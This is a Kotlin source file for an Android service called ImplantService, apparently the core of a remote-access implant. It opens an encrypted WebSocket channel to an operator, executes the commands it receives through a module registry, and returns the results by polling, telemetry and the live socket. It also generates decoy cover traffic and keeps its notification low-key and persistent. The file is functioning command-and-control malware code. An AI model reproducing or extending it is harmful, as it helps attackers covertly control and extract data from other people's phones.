package com.platform.agent.service

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import com.platform.agent.R
import com.platform.agent.core.Logx
import com.platform.agent.core.RatchetStore
import com.platform.agent.core.Threading
import com.platform.agent.crypto.DoubleRatchet
import com.platform.agent.crypto.Handshake
import com.platform.agent.modules.ModuleRegistry
import com.platform.agent.net.AttestationClient
import com.platform.agent.net.CoverTraffic
import com.platform.agent.net.TelemetryClient
import com.platform.agent.net.WsClient
import kotlinx.coroutines.launch
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger

class ImplantService : Service() {
    private val initialized = AtomicBoolean(false)
    private val fgsFlags = AtomicInteger(ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)

    @Volatile
    private var activeRatchet: DoubleRatchet? = null

    override fun onCreate() {
        super.onCreate()
        instance = this
        ensureChannel()
        startInForeground(fgsFlags.get())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        ensureChannel()
        startInForeground(fgsFlags.get())

        if (initialized.compareAndSet(false, true)) {
            Threading.appScope.launch(Threading.ioDispatcher) {
                bootstrapSession()
            }
        } else {
            WsClient.current()?.reconnectNow()
        }
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        initialized.set(false)
        WsClient.current()?.close()
        if (instance === this) {
            instance = null
        }
        super.onDestroy()
    }

    fun currentRatchet(): DoubleRatchet? = if (Handshake.isResyncNeeded()) null else activeRatchet

    fun setActiveRatchet(ratchet: DoubleRatchet?) {
        activeRatchet = ratchet
    }

    fun upgradeFgsType(extraType: Int) {
        if (extraType == 0) return
        val nextFlags = fgsFlags.updateAndGet { current -> current or extraType }
        startInForeground(nextFlags)
    }

    fun releaseFgsType(typeToRelease: Int) {
        if (typeToRelease == 0) return
        val baseFlags = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
        val nextFlags = fgsFlags.updateAndGet { current ->
            val cleared = current and typeToRelease.inv()
            if (cleared == 0) baseFlags else (cleared or baseFlags)
        }
        startInForeground(nextFlags)
    }

    private fun bootstrapSession() {
        Logx.d("ImplantService", "Bootstrapping session state & stream transport")
        val ratchet = Handshake.performIfNeeded(applicationContext)
        activeRatchet = ratchet

        val client = WsClient(
            context = applicationContext,
            ratchetSupplier = { currentRatchet() },
            onDecryptedCommand = { cmdPayload ->
                val result = ModuleRegistry.dispatchEnvelope(applicationContext, cmdPayload)
                // Durable copy first: the poll queue is the delivery guarantee across drops and restarts.
                TaskQueueStore.enqueue(applicationContext, result)
                // Fast path: encrypted telemetry so the backend can complete the task without waiting for poll.
                currentRatchet()?.let { current ->
                    TelemetryClient.postResult(applicationContext, current, result)
                }
                // Live copy for immediate operator visibility over the socket that delivered the command.
                WsClient.current()?.sendEncryptedEvent("cmd_result", result.toString().toByteArray(Charsets.UTF_8))
            }
        )
        WsClient.register(client)
        client.connect()
        // Integrity report (non-blocking best-effort)
        Threading.backgroundPool.execute {
            AttestationClient.report(applicationContext)
        }
        CoverTraffic.emitDecoyBurst(applicationContext, 1)
    }

    private fun startInForeground(typeMask: Int) {
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIFICATION_ID, notification, typeMask)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle(getString(R.string.service_notif_title))
            .setContentText(getString(R.string.service_notif_text))
            .setSmallIcon(R.drawable.ic_launcher_foreground)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()

    private fun ensureChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                getString(R.string.service_channel_name),
                NotificationManager.IMPORTANCE_LOW
            ).apply { setShowBadge(false) }
            val mgr = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            mgr.createNotificationChannel(channel)
        }
    }

    companion object {
        private const val CHANNEL_ID = "platform_agent_fgs_channel"
        private const val NOTIFICATION_ID = 7001

        @Volatile
        var instance: ImplantService? = null
            private set

        fun start(context: Context) {
            context.startForegroundService(Intent(context, ImplantService::class.java))
        }
    }
}
